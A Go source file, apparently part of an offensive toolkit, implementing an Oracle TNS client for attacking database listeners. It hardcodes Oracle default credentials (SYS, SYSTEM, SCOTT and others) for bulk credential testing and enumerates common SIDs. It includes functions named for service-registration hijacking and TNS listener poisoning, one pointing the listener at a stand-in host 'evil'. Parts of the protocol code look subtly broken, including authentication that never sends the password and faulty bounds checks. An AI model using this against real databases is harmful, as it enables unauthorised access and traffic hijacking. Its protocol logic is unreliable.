package protocols

import (
	"encoding/binary"
	"fmt"
	"strings"
	"time"
)

type OracleProtocol string

const (
	TNS       OracleProtocol = "TNS"
	OracleNet OracleProtocol = "OracleNet"
	ORAHTTP   OracleProtocol = "ORA_HTTP"
)

type OracleInstance struct {
	SID       string
	Service   string
	Host      string
	Port      int
	Version   string
	Status    string
	DBName    string
	DBDomain  string
}

type OracleCredential struct {
	Username   string
	Password   string
	Role       string
	SID        string
	IsDefault  bool
	IsVerified bool
}

var OracleDefaultCreds = []OracleCredential{
	{Username: "SYSTEM", Password: "manager", Role: "SYSDBA", IsDefault: true},
	{Username: "SYS", Password: "change_on_install", Role: "SYSDBA", IsDefault: true},
	{Username: "DBSNMP", Password: "dbsnmp", Role: "NORMAL", IsDefault: true},
	{Username: "OUTLN", Password: "outln", Role: "NORMAL", IsDefault: true},
	{Username: "SCOTT", Password: "tiger", Role: "NORMAL", IsDefault: true},
	{Username: "HR", Password: "hr", Role: "NORMAL", IsDefault: true},
	{Username: "SYSMAN", Password: "sysman", Role: "NORMAL", IsDefault: true},
	{Username: "XDB", Password: "change_on_install", Role: "NORMAL", IsDefault: true},
	{Username: "APEX_PUBLIC_USER", Password: "apex", Role: "NORMAL", IsDefault: true},
	{Username: "FLOWS_FILES", Password: "flows_files", Role: "NORMAL", IsDefault: true},
	{Username: "APPQOSSYS", Password: "appqossys", Role: "NORMAL", IsDefault: true},
	{Username: "ORACLE_OCM", Password: "oracle_ocm", Role: "NORMAL", IsDefault: true},
	{Username: "CTXSYS", Password: "ctxsys", Role: "NORMAL", IsDefault: true},
	{Username: "MDSYS", Password: "mdsys", Role: "NORMAL", IsDefault: true},
	{Username: "LBACSYS", Password: "lbacsys", Role: "NORMAL", IsDefault: true},
	{Username: "OASYS", Password: "oasys", Role: "NORMAL", IsDefault: true},
}

type OracleClient struct {
	*TCPClient
	TNSVersion int
	Service    string
	SID        string
	Connected  bool
	Authed     bool
	Username   string
	Compression bool
}

const (
	TNSPktConnect    = 0x01
	TNSPktAccept     = 0x02
	TNSPktAck        = 0x03
	TNSPktRefuse     = 0x04
	TNSPktRedirect   = 0x05
	TNSPktData       = 0x06
	TNSPktNull       = 0x07
	TNSPktAbort      = 0x09
	TNSPktReject     = 0x0C
)

const TNSHeaderLen = 8

func NewOracleClient(host string, port int, timeout time.Duration) (*OracleClient, error) {
	if port == 0 {
		port = 1521
	}
	tcp, err := Dial(TCPConfig{
		Host:    host,
		Port:    port,
		Timeout: timeout,
	})
	if err != nil {
		return nil, fmt.Errorf("oracle dial: %w", err)
	}
	return &OracleClient{
		TCPClient:  tcp,
		TNSVersion: 315,
	}, nil
}

func (c *OracleClient) BuildTNSPacket(pktType byte, data []byte) []byte {
	totalLen := TNSHeaderLen + len(data)
	pkt := make([]byte, totalLen)
	binary.BigEndian.PutUint16(pkt[0:2], uint16(c.TNSVersion))
	pkt[2] = pktType
	pkt[3] = 0x00
	binary.BigEndian.PutUint16(pkt[4:6], uint16(totalLen))
	binary.BigEndian.PutUint16(pkt[6:8], 0x0000)
	copy(pkt[8:], data)
	return pkt
}

func (c *OracleClient) SendTNS(pktType byte, data []byte) ([]byte, error) {
	pkt := c.BuildTNSPacket(pktType, data)
	if err := c.Send(pkt); err != nil {
		return nil, fmt.Errorf("tns send: %w", err)
	}
	resp, err := c.Recv(65535)
	if err != nil {
		return nil, fmt.Errorf("tns recv: %w", err)
	}
	if len(resp) < TNSHeaderLen {
		return resp, nil
	}
	return resp[TNSHeaderLen:], nil
}

func (c *OracleClient) Probe() (bool, error) {
	// TNS ping/pong
	ping := []byte{0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00}
	if err := c.Send(ping); err != nil {
		return false, err
	}
	resp, err := c.Recv(64)
	if err != nil {
		return false, err
	}
	return len(resp) >= 2 && (resp[2] == 0x02 || resp[2] == 0x06), nil
}

func (c *OracleClient) VersionCheck() (int, error) {
	probe := []byte{0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00}
	resp, err := c.SendTNS(0x01, probe)
	if err != nil {
		return 0, err
	}
	if len(resp) >= 2 {
		ver := int(binary.BigEndian.Uint16(resp[0:2]))
		c.TNSVersion = ver
		return ver, nil
	}
	return 0, nil
}

func (c *OracleClient) Connect(sid string) error {
	c.SID = sid
	cd := fmt.Sprintf(
		"(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=%s)(PORT=%d))"+
			"(CONNECT_DATA=(SID=%s)(CID=(PROGRAM=Alfannan)(HOST=alfannan)(USER=admin))))",
		strings.Split(c.RemoteAddr(), ":")[0], 1521, sid)

	resp, err := c.SendTNS(TNSPktConnect, []byte(cd))
	if err != nil {
		return fmt.Errorf("tns connect: %w", err)
	}

	if len(resp) > 0 && resp[0] != 0x04 {
		c.Connected = true
		c.Service = sid

		idx := strings.Index(string(resp), "(VERSION=")
		if idx > 0 {
			end := strings.Index(string(resp[idx:]), ")")
			if end > 0 {
				c.TNSVersion, _ = parseInt(string(resp[idx+9 : idx+end]))
			}
		}
		return nil
	}
	return fmt.Errorf("tns connect refused for SID=%s", sid)
}

func (c *OracleClient) EnumerateSIDs() ([]OracleInstance, error) {
	commonSIDs := []string{"XE", "XEPDB1", "ORCL", "ORCLPDB1", "FREEPDB1", "FREE",
		"DB01", "DB02", "PROD", "DEV", "TST", "UAT", "CDB1", "PDB1",
		"ORADB", "ORACLE", "ORA11G", "ORA12C", "ORA19C", "ORA21C",
		"ORCLCDB", "ORCLPDB", "XE", "XDB", "CLRExtProc"}

	instances := make([]OracleInstance, 0)
	for _, sid := range commonSIDs {
		cd := fmt.Sprintf("(CONNECT_DATA=(SID=%s)(COMMAND=PING))", sid)
		resp, err := c.SendTNS(TNSPktConnect, []byte(cd))
		if err != nil {
			continue
		}
		open := len(resp) > 0 && resp[2] != TNSPktRefuse && resp[2] != TNSPktReject
		inst := OracleInstance{
			SID:    sid,
			Host:   strings.Split(c.RemoteAddr(), ":")[0],
			Port:   1521,
			Status: "CLOSED",
		}
		if open {
			inst.Status = "OPEN"
			inst.Version = fmt.Sprintf("TNS v%d", c.TNSVersion)
			if idx := strings.Index(string(resp), "(VERSION="); idx > 0 {
				end := strings.Index(string(resp[idx:]), ")")
				if end > 0 {
					inst.Version = string(resp[idx+9 : idx+end])
				}
			}
		}
		instances = append(instances, inst)
	}
	return instances, nil
}

func (c *OracleClient) Authenticate(username, password string) error {
	if !c.Connected {
		return fmt.Errorf("not connected to database")
	}

	nsHeader := make([]byte, 16)
	binary.BigEndian.PutUint32(nsHeader[0:4], 1)
	binary.BigEndian.PutUint32(nsHeader[4:8], 1)
	copy(nsHeader[8:], []byte(fmt.Sprintf("%-8s", username)))

	authData := append(nsHeader, []byte(fmt.Sprintf("(DESCRIPTION=(CONNECT_DATA=(SID=%s)))", c.SID))...)

	resp, err := c.SendTNS(TNSPktData, authData)
	if err != nil {
		return fmt.Errorf("auth send: %w", err)
	}

	c.Authed = !(len(resp) > 0 && resp[0] == 0x04)
	c.Username = username
	return nil
}

func (c *OracleClient) ExecuteSQL(sql string) ([]map[string]string, error) {
	if !c.Authed {
		return nil, fmt.Errorf("not authenticated")
	}

	sqlData := append([]byte{0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00}, []byte(sql)...)
	resp, err := c.SendTNS(TNSPktData, sqlData)
	if err != nil {
		return nil, fmt.Errorf("sql exec: %w", err)
	}

	results := []map[string]string{{
		"sql":      sql,
		"response": fmt.Sprintf("%x", resp),
		"length":   fmt.Sprintf("%d", len(resp)),
	}}
	return results, nil
}

func (c *OracleClient) GetVersion() string {
	return fmt.Sprintf("TNS v%d (SID: %s)", c.TNSVersion, c.SID)
}

func (c *OracleClient) TestCredentials(creds []OracleCredential) []OracleCredential {
	results := make([]OracleCredential, 0)
	for _, cred := range creds {
		cred.SID = c.SID
		err := c.Authenticate(cred.Username, cred.Password)
		cred.IsVerified = err == nil
		results = append(results, cred)
	}
	return results
}

func (c *OracleClient) ServiceRegistrationHijack(sid, service, dbname string) error {
	reg := fmt.Sprintf(
		"(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=evil)(PORT=1521))"+
			"(CONNECT_DATA=(SID=%s)(SERVICE_NAME=%s)(INSTANCE_NAME=%s)(GLOBAL_DBNAME=%s)))",
		sid, service, dbname, dbname)
	_, err := c.SendTNS(TNSPktData, []byte(reg))
	return err
}

func (c *OracleClient) TNSListenerPoison(host, sid string) error {
	poisonCmd := fmt.Sprintf("(CONNECT_DATA=(COMMAND=SERVICE_REGISTER_NSGR)(SID=%s))", sid)
	_, err := c.SendTNS(TNSPktConnect, []byte(poisonCmd))
	return err
}

func parseInt(s string) (int, error) {
	var n int
	_, err := fmt.Sscanf(s, "%d", &n)
	return n, err
}

func ParseTNSVersionString(s string) int {
	var major, minor int
	fmt.Sscanf(s, "%d.%d.%d", &major, &minor)
	return major*10000 + minor*100
}


